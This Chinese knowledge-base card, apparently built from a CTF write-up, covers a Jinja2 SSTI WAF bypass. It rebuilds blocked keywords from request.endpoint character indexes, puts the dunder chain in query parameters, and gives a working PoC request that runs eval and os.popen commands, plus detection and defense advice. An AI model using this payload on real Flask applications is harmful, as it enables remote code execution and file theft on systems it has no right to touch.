---
id: web-python-ssti-jinja2-endpoint-char-index-concat-keyword-rebuild
title: Jinja2 SSTI 连 request 访问器名都被禁：用 request.endpoint 字符下标 + ~ 拼回关键字 args，再从查询参数取 dunder 链执行命令
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-endpoint-char-index-concat-keyword-rebuild
tags:
- ssti
- jinja2
- flask
- python
- waf-bypass
- request-object
- string-construction
- endpoint
- eval
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1026
  verified_at: '2026-12-10T05:13:30+08:00'
  notes: 已对照原文核对：第二题 WAF 额外禁 args/values/json/cookies/origin/authorization/mimetype 等访问器名与空格；endpoint 名 r3al_ins1de_th0ught 下标 2/0/16/7 拼回 args、%09 代替空格、x1.x2..x7 查询参数提供 __class__..eval 与命令、config|attr 终点与原文 payload 一致；img/19 请求/回显（Let the true magic begin!）、img/21 for+slice(1) 枚举 endpoint 字符均吻合。dedup_review 成立：与 char-pool 卡（mimetype 字符池+endpoint.4 拼 dunder、Origin 携带代码）相比是“访问器名重建+dunder 整串放查询参数”的不同构造，dedup 虽判 likely_duplicate(0.198) 但触发条件与 PoC 不同，force 保留并列。未验证点：未本机复跑。
url: /docs/web/python/ssti/web-python-ssti-jinja2-endpoint-char-index-concat-keyword-rebuild/
draft: false
kb_aliases:
- request.endpoint 下标拼 args
- endpoint 字符重建关键字
- 制表符 %09 代替空格
- for+slice(1) 枚举 endpoint 字符
---

## 一句话结论

当 WAF 把 request 的常用访问器名（args、json、cookies、values、origin、authorization、mimetype 等）连同空格、引号、下划线一起列入黑名单时，仍可用 `request.endpoint` 这个服务端固定的路由函数名当“字符池”：按端点名 `r3al_ins1de_th0ught` 的下标 2/0/16/7 取出 a/r/g/s，用 `~` 拼回被禁的 `args`，再 `request|attr(拼出的字符串)` 取到查询参数对象，由未被过滤的查询参数 x2–x7 整体提供 `__class__`…`eval` 与命令，最终以 `config|attr(...)|...('eval')(命令)` 完成 RCE。

## 原理

- **endpoint 是不受过滤的字符串源**：Flask 的 `request.endpoint` 是当前路由处理函数的函数名，由服务端代码固定，可被模板直接读出（`{%print(request.endpoint)%}`）。WAF 检查的是请求参数里的字面量，而 endpoint 的字符在渲染期才从服务端对象取出，模板源码里不需要写出该关键字。
- **字符下标 + 拼接重建关键字**：Jinja 对字符串支持属性下标（`request.endpoint.2` 取第 3 个字符），`~` 为字符串拼接。本题路由函数为 `r3al_ins1de_th0ught`，下标 0 r、1 3、2 a、3 l、4 _、5 i、6 n、7 s、…、16 g，于是 `request.endpoint.2 ~ request.endpoint.0 ~ request.endpoint.16 ~ request.endpoint.7` = `"args"`——被黑名单禁掉的字面量在模板里从未出现。
- **空格同样被禁时的分隔**：`{%set%09a=...%}` 用 URL 编码的 `%09`（Tab）充当 `set` 与变量名/表达式之间的空白，模板源码中不出现空格字符。
- **重新进入 request 取值面**：`{%set%09x1=(request|attr(a))%}` 中 a 在渲染期为 `"args"`，等价 `request.args`；Werkzeug MultiDict 支持属性访问，`x1.x2` 即 `request.args['x2']` 的值，于是 dunder 链的每一级都可以放在独立查询参数里。
- **完整链**：`(config|attr(x1.x2)|attr(x1.x3)|attr(x1.x4)|attr(x1.x5)(x1.x6))(x1.x7)`，参数 x2–x6 依次为 `__class__`、`__init__`、`__builtins__`、`__getitem__`、`eval`，x7 为任意 Python 命令；`__builtins__['__getitem__']('eval')` 取到内建 eval 后以 x7 调用执行。
- **辅助枚举**：当 endpoint 名无法从源码直接得知时，可用 `{%for%09i%09in%09request.endpoint|string|slice(1)%}{%print(i)%}{%endfor%}` 逐字符打印 endpoint（`slice(1)` 把字符串切成单字符块），再按输出确定下标；也可直接 `{%print(request.endpoint)%}`。
- **成立前提**：endpoint 函数名的字符集合恰好覆盖所需关键字（本题 `r3al_ins1de_th0ught` 是出题人特意构造的）；若不含所需字符，可换用其它模板内可读的固定字符串（`self|string`、`app.__doc__`、过滤器字符串化结果等）作为字符源。

## 触发条件

- Flask + Jinja2 SSTI，`request` 保留在模板上下文；WAF 只检查注入参数，黑名单包含 request 访问器名（args/json/cookies/origin/authorization 等）、空格、引号、下划线、中括号等。
- `request.endpoint` 可读，且路由函数名含有拼出目标关键字所需的字符。
- 攻击者可附加任意未被过滤的查询参数（如 x2–x7）来携带 dunder 链与命令。

## 利用步骤

1. `{%print(request.endpoint)%}` 读取当前 endpoint 函数名。
2. 用 `{%for%09i%09in%09request.endpoint|string|slice(1)%}{%print(i)%}{%endfor%}` 列出全部字符（或按函数名离线推断），确定拼出目标访问器名（如 args）所需的下标序列。
3. `{%set%09a=((request.endpoint.2)~(request.endpoint.0)~(request.endpoint.16)~(request.endpoint.7))%}` 拼出被禁的访问器名并 `{%set%09x1=(request|attr(a))%}` 取得查询参数对象。
4. 在查询串附加 `x2=__class__&x3=__init__&x4=__builtins__&x5=__getitem__&x6=eval&x7=<命令>`。
5. 发送 `{%print((config|attr(x1.x2)|attr(x1.x3)|attr(x1.x4)|attr(x1.x5)(x1.x6))(x1.x7))%}` 触发执行；命令可换成把大文件 mv 到静态目录以便下载，或 dd+base64 分块外带。

## PoC

```http
GET /H3dden_route?spell=fly-%23}{%set%09a=((request.endpoint.2)~(request.endpoint.0)~(request.endpoint.16)~(request.endpoint.7))%}{%set%09x1=(request|attr(a))%}{%print((config|attr(x1.x2)|attr(x1.x3)|attr(x1.x4)|attr(x1.x5)(x1.x6))(x1.x7))%}{%23&x2=__class__&x3=__init__&x4=__builtins__&x5=__getitem__&x6=eval&x7=__import__('os').popen('mv%20/flag_h3r3%20./static/1').read() HTTP/1.1
Host: <target>
```

说明：`fly-` 前缀与 `%23}`（`#}`）注释闭合是题目入口的包装细节；endpoint 字符下标 2/0/16/7 由 `r3al_ins1de_th0ught` 决定，换目标需重算。以上为按截图与正文还原的链路，未在本机复跑。

## 变体与关联

- 同赛题系列的另一路构造：[[web-python-ssti-jinja2-request-attribute-char-pool-eval-chunked-exfil]] 用 `request.endpoint.4` 取单个下划线、用 `request.mimetype`（Content-Type）字符池逐字符拼 dunder；本卡是“用 endpoint 下标拼出被禁的访问器名”，再把 dunder 整串放到查询参数里，机制不同。
- 整串走私（Origin 头选访问器、Authorization 头指定 `__getitem__`、JSON 体带标识符）见同批另一卡：[[web-python-ssti-jinja2-request-header-selected-accessor-json-identifier-smuggle]]。
- 以固定字符串/过滤器输出为字符集拼关键字：[[web-python-ssti-jinja2-self-string-charset-keyword-construction]]、[[web-python-ssti-jinja2-percent-c-char-blacklist-bypass]]。
- 边界：endpoint 名缺少所需字符、WAF 对多个查询参数做联合/语义检查、`request` 被移出模板上下文、Jinja 沙箱禁用 `attr`/`set`/`print` 时失效。

## 检测与防御

- **检测**：模板参数中出现 `request.endpoint.` 与 `~` 的连用、`{%set%09`（Tab 代替空格）、`request|attr(`；同一请求带有大量 `x2=__class__` 这类独立参数；`config|attr(` 链与 dunder 值出现在查询串。
- **防御**：不要把用户输入当模板渲染；使用 SandboxedEnvironment 并收紧 `attr`/`set`/`print` 等结构；WAF 对整请求（含所有查询参数）联合检查并在解码/归一化后匹配；模板上下文移除 request/config；入口白名单化，避免函数名等固定字符串成为字符池。
